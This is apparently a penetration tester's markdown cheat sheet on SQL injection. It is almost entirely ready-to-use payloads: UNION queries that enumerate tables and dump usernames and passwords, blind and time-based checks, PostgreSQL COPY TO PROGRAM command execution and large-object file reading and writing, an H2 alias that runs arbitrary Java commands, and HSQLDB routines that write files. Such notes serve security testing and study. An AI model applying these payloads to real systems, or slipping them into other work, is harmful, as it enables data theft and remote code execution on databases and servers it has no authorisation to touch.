# SQL Injection

Useful resource: [https://portswigger.net/web-security/sql-injection/cheat-sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

DB version query:

```sql
Microsoft, MySQL : SELECT @@version

Oracle: SELECT * FROM v$version

PostgreSQL: SELECT version()

SQLite: sqlite_version()
```

Get database name:

```sql
0 UNION SELECT 1,2,database()
```

Get list of tables in db:

```sql
0 UNION SELECT 1,2, group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one
```

Get list of columns in table:

```sql
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'
```

Extract information:

```sql
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
```


Time based check :

```sql
admin123' UNION SELECT SLEEP(5);--
```

Note: If no delay is returned, the number of columns could be wrong.


In **UNION-based SQLi**, the columns types must match; NULL is convertable in any (nullable) type and it's useful to enumerate the correct number of columns.

```sql
' UNION SELECT NULL,NULL,NULL--
```


When dealing with **ORACLE** DBs, every SELECT query must be accompanied by the FROM clause and it has to specify a valid table:

```sql
' UNION SELECT NULL FROM DUAL--
```

With **Blind SQLi** sometimes no feedback is returned regardless of whether the query returns any data. In these cases could be useful to trigger conditional errors; ery often, an unhandled error thrown by the database causes some difference in the application's response, such as an error message.

```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a 
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

Turn visible some Blind SQLi results - applicable when there's a database error pattern disclosure:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

## PostgreSQL

When single quotes and double quotes are escaped, it' possible to use double dollar `$$` as string terminator:

```sql
SELECT $$hello$$
```

It's also possible define custom tags as follows:

```sql
SELECT $mytag$hello$mytag$
```

Execute system commands with `COPY`;  this command can also copy data to or from a program or command if the database user has the `pg_execute_server_program` role.

```sql
COPY (select 'a') TO PROGRAM '<COMMAND>' 
```

### Large Objects

Large Objects are useful when dealing with binary format files such as PDFs, EXEs, DLLs, etc.

- `copy_to` is not suitable.

PostgreSQL stores large objects by splitting them into chunks of 2KB each. These chunks are stored as separate rows in the `pg_largeobject` table. Each chunk corresponds to a "page" identified by a `pageno` (page number). The size of each page is limited to `2048` bytes (2KB), which is defined by the constant `LOBLKSIZE`.


Create a large object from a file as follows:

```sql
-- Without specifying loid* - random loid in return
select lo_import('<path to file>');
-- Specifying loid
select lo_import('<path to file>', <loid>);
```

\*`loid` is a number that identifies the large object. If not specified, it's random.

Verify existing large objects:

```sql
select loid, pageno, encode(data, 'escape') from pg_largeobject;

-- or
\lo_list
```

Update large object:

```sql
update pg_largeobject set data=decode('<b64 data>', 'base64') where loid=<loid> and pageno=<page number>;

update pg_largeobject set data=decode('<hex data>', 'hex') where loid=<loid> and pageno=<page number>;
```

Add new page to large object:

```shell
INSERT INTO PG_LARGEOBJECT (loid, pageno, data) VALUES (<loid>, <page>, decode('<b64 data>', 'base64'))
```

Export large object to file:

```sql
select lo_export(<loid>, '<output path>');
```

Delete large object:

```sql
SELECT lo_unlink(<loid>)

-- or
\lo_unlink <loid>
```

## H2 SQLi to RCE

Define a user-defined function (alias) running Java code.

Alias returning command output as string; useful when performing UNION based SQLi:

```sql
CREATE ALIAS EXEC AS 'String e(String cmd) throws java.io.IOException {java.lang.Runtime rt= java.lang.Runtime.getRuntime();java.lang.Process process = rt.exec(cmd);java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(process.getInputStream()));java.lang.StringBuilder builder = new java.lang.StringBuilder();String line = null;while ( (line = reader.readLine()) != null) {builder.append(line);}; return builder.toString();}'
```

Alias running a command without returning any input:

```sql
CREATE ALIAS EXEC AS 'void e(String cmd) throws java.io.IOException {java.lang.Runtime rt= java.lang.Runtime.getRuntime();rt.exec(cmd);}'
```

**Note**: it's possible to use `$$` as string delimiter instead of `'`.

## HSQLDB

SQLDB (HyperSQL DataBase) is a relational database management system written in Java. It supports a wide range of SQL standards and can run in-memory or in server mode. It is often used in Java applications for lightweight database needs.

- HSQLDB ommonly port is `9001`.
- It's possible to connect to an HSQLDB instance using the HSQLDB client tool, which is included in the `hsqldb.jar` file downloadable from the official [HSQLDB website](https://sourceforge.net/projects/hsqldb/files/hsqldb/).


```bash
java -cp hsqldb.jar org.hsqldb.util.DatabaseManagerSwing --url jdbc:hsqldb:hsql://<target host>:9001/CRX --user <user> --password <password>
```

HSQLDB servers rely on **Access Control Lists (ACLs)** or network layer protections to restrict access beyond usernames and passwords:

- ACLs may be defined in `.properties`  files.

HSQLDB supports custom Java routines, which means you can execute Java code from within the database. This feature can be leveraged for advanced actions like limited remote code execution.

- Beside Standard Java Libraries, Java routines can use all static methods in libraries that are currently loaded in the classpath. 

Create a custom function that return currently system properties:

```sql
/* Create the function*/
 CREATE FUNCTION systemprop(IN key VARCHAR) RETURNS VARCHAR 
  LANGUAGE JAVA 
  DETERMINISTIC NO SQL
  EXTERNAL NAME 'CLASSPATH:java.lang.System.getProperty'

/* Retrieve classpath*/
VALUES(systemprop('java.class.path'))

/* Retrieve classpath*/
VALUES(systemprop('user.dir'))
```

Invoked methods must follow these requirements:

- The method must be static.
- The method parameters must be primitives or types that map to SQL types.
- The method must return a primitive, an object that maps to a SQL type, or _void_.
- The method must run code directly or write files to the system.

File write custom procedure using `com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename`:

```sql
/* Define file write procedure*/
CREATE PROCEDURE writeBytesToFilename(IN paramString VARCHAR, IN paramArrayOfByte VARBINARY(1024)) 
  LANGUAGE JAVA 
  DETERMINISTIC NO SQL
  EXTERNAL NAME 'CLASSPATH:com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename'
  
/* Invoke the procedure - data is ASCII HEX encoded*/
call writeBytesToFilename('test.txt', cast ('497420776f726b656421' AS VARBINARY(1024)))
```
